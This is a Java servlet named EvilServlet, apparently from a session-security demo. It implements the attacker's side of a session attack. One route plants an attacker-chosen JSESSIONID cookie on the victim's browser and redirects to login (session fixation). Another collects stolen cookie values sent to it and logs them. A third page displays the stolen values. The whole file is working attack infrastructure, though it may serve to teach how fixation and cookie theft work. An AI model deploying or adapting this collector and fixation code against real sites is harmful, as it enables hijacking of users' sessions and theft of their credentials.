package demo.session;

import jakarta.servlet.ServletException;
import jakarta.servlet.http.Cookie;
import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import java.io.IOException;
import java.time.LocalTime;
import java.util.List;
import java.util.concurrent.CopyOnWriteArrayList;

public class EvilServlet extends HttpServlet {

    public static final List<String> STOLEN = new CopyOnWriteArrayList<>();

    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws ServletException, IOException {
        String path = req.getPathInfo() == null ? "" : req.getPathInfo();
        switch (path) {
            case "/plant" -> plant(req, resp);
            case "/collect" -> collect(req, resp);
            case "/stolen" -> req.getRequestDispatcher("/WEB-INF/stolen.jsp").forward(req, resp);
            default -> resp.sendError(404);
        }
    }

    private void plant(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        Cookie planted = new Cookie("JSESSIONID", req.getParameter("sid"));
        planted.setPath("/");
        resp.addCookie(planted);
        resp.sendRedirect("/login");
    }

    private void collect(HttpServletRequest req, HttpServletResponse resp) {
        String entry = LocalTime.now().withNano(0) + "  " + req.getParameter("c");
        STOLEN.add(entry);
        System.out.println("[attacker] received: " + entry);
        resp.setStatus(204);
    }
}
